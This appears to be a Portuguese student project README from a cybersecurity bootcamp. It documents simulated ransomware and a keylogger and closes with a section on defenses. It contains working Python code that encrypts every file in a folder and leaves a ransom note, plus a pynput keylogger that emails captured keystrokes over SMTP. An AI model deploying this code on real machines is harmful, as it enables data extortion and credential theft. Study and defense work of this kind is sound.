1. Resumo do Passo a Passo (Aulas da DIO)Com base nas etapas do módulo prático que acompanhei na DIO, organizei o fluxo de execução e estudo em ambiente 100% isolado e controlado:   Preparação e Conceitos IniciaisRevisão da introdução e de exemplos de malwares para entender o comportamento de cada ameaça antes de codificar.Construção do ambiente de testes isolado (máquina virtual / pasta de laboratório) para evitar qualquer impacto fora do escopo educacional.Simulação de RansomwareCriação das funções do ransomware e análise dos códigos de cada função.   Execução do script para criptografar os arquivos de teste e, em seguida, validação da etapa de descriptografia para garantir reversibilidade no laboratório.   Simulação de KeyloggerIntrodução ao conceito de keylogger e criação do script (keylogger.py).   Execução de keylogger.py para registrar teclas, técnicas para tornar o processo mais furtivo ao usuário e implementação do envio remoto/automático dos dados capturados.   Fechamento, Defesa e EntregaExportação/análise dos dados em ambiente controlado e estudo de como se proteger contra esses ataques.Organização do repositório no GitHub com documentação detalhada, scripts e evidências para submeter em Entregar Projeto.2. Solução e Documentação em Primeira Pessoa (Pronta para o GitHub)Abaixo está a proposta de README.md e o esqueleto dos scripts em primeira pessoa, alinhados ao que foi abordado no curso:   Markdown# Simulação de Malware em Python (Ransomware e Keylogger) — Ambiente Controlado

> ⚠️ **Aviso Educacional:** Todo o código e os experimentos deste repositório foram desenvolvidos e executados exclusivamente em ambiente virtualizado e controlado, com finalidade estritamente educacional e de defesa cibernética, como parte do *Bootcamp Santander Cibersegurança do Zero à Prática* (DIO).

## Sobre o Projeto

Neste desafio prático, eu implementei e documentei simulações educacionais de **Ransomware** e **Keylogger** em Python para compreender na prática como essas ameaças operam, quais brechas exploram e como estruturar defesas eficazes contra elas.

### Etapas acompanhadas no curso
- Introdução e exemplos de malwares
- Construção do ambiente controlado de testes
- **Ransomware:** criação das funções, análise dos códigos, execução da criptografia em arquivos de teste e validação da descriptografia
- **Keylogger:** criação e execução do `keylogger.py`, estratégias para torná-lo mais furtivo e envio remoto dos dados capturados em ambiente controlado
- Medidas de proteção e prevenção

## Estrutura do Repositório

```text
├── ransomware/
│   ├── encrypt_demo.py
│   └── decrypt_demo.py
├── keylogger/
│   └── keylogger.py
├── images/          # Capturas de tela dos testes em ambiente isolado (opcional)
└── README.md
1. Ransomware Simulado (Criptografia e Descriptografia)No laboratório, eu criei arquivos fictícios de teste dentro de uma pasta isolada para simular o sequestro de dados sem risco a arquivos reais.Criptografia (cryptography.fernet): gera uma chave simétrica e criptografa o conteúdo dos arquivos de teste da pasta alvo, além de gerar uma nota/mensagem informativa de simulação de resgate.Descriptografia: utiliza a mesma chave gerada no laboratório para restaurar os arquivos originais, reforçando a importância de chaves e backups fora do alcance do atacante.Pythonfrom pathlib import Path
from cryptography.fernet import Fernet


def gerar_chave(caminho_chave: Path) -> bytes:
    chave = Fernet.generate_key()
    caminho_chave.write_bytes(chave)
    return chave


def criptografar_pasta(pasta_alvo: Path, chave: bytes) -> None:
    fernet = Fernet(chave)
    for arquivo in pasta_alvo.iterdir():
        if arquivo.is_file() and arquivo.name != "LEIA_ME_SIMULACAO.txt":
            dados_originais = arquivo.read_bytes()
            arquivo.write_bytes(fernet.encrypt(dados_originais))


def gerar_mensagem_resgate(pasta_alvo: Path) -> None:
    mensagem = (
        "SIMULACAO EDUCACIONAL - ransomware em ambiente controlado.\n"
        "Seus arquivos de teste foram criptografados para fins de aprendizado."
    )
    (pasta_alvo / "LEIA_ME_SIMULACAO.txt").write_text(mensagem, encoding="utf-8")


def descriptografar_pasta(pasta_alvo: Path, chave: bytes) -> None:
    fernet = Fernet(chave)
    for arquivo in pasta_alvo.iterdir():
        if arquivo.is_file() and arquivo.name != "LEIA_ME_SIMULACAO.txt":
            dados_criptografados = arquivo.read_bytes()
            arquivo.write_bytes(fernet.decrypt(dados_criptografados))
2. Keylogger Simulado e Envio em Ambiente ControladoPara entender como malwares de captura de teclas funcionam, eu implementei um script com pynput registrando eventos de teclado em um arquivo .txt local no ambiente de teste, analisando também como técnicas de execução silenciosa/furtiva ocorrem e como o envio de logs pode ser estruturado via smtplib em uma conta de teste isolada.Pythonimport smtplib
from email.message import EmailMessage
from pathlib import Path
from pynput import keyboard

LOG_FILE = Path("teclas_capturadas.txt")


def registrar_tecla(tecla) -> None:
    try:
        texto = tecla.char if tecla.char is not None else f"[{tecla.name}]"
    except AttributeError:
        texto = f"[{tecla}]"
    with LOG_FILE.open("a", encoding="utf-8") as f:
        f.write(texto)


def enviar_log_email(
    remetente: str,
    senha_app: str,
    destinatario: str,
    smtp_server: str = "smtp.gmail.com",
    smtp_port: int = 587,
) -> None:
    if not LOG_FILE.exists():
        return
    msg = EmailMessage()
    msg["Subject"] = "Log de Teste - Keylogger Educacional"
    msg["From"] = remetente
    msg["To"] = destinatario
    msg.set_content(LOG_FILE.read_text(encoding="utf-8"))

    with smtplib.SMTP(smtp_server, smtp_port) as server:
        server.starttls()
        server.login(remetente, senha_app)
        server.send_message(msg)


if __name__ == "__main__":
    with keyboard.Listener(on_press=registrar_tecla) as listener:
        listener.join()
3. Reflexão sobre Defesa e PrevençãoA partir dos testes e das aulas sobre como nos proteger, destaco as principais camadas de defesa:Antivírus e EDR: detecção comportamental e de assinatura contra processos suspeitos, manipulação de hooks de teclado e alterações em massa de arquivos.Firewall e Controle de Rede: bloqueio de conexões de saída (egress) não autorizadas, reduzindo a exfiltração remota de dados capturados.Sandboxing e Isolamento: execução de arquivos desconhecidos e scripts em ambientes isolados antes de confiá-los ao sistema principal.Backups e Princípio do Menor Privilégio: backups offline/imutáveis (essenciais contra ransomware) e usuários sem privilégios administrativos desnecessários limitam o impacto de um script malicioso.Conscientização do Usuário: evitar abrir anexos ou executáveis de origem duvidosa, verificar links e usar autenticação multifator (MFA), já que a engenharia social costuma ser a porta de entrada.AprendizadosEste desafio consolidou minha visão prática sobre como um código relativamente simples em Python pode simular comportamentos críticos de ransomware e keylogger, reforçando por que defesa em profundidade, monitoramento de rede e boas práticas do usuário são indispensáveis.
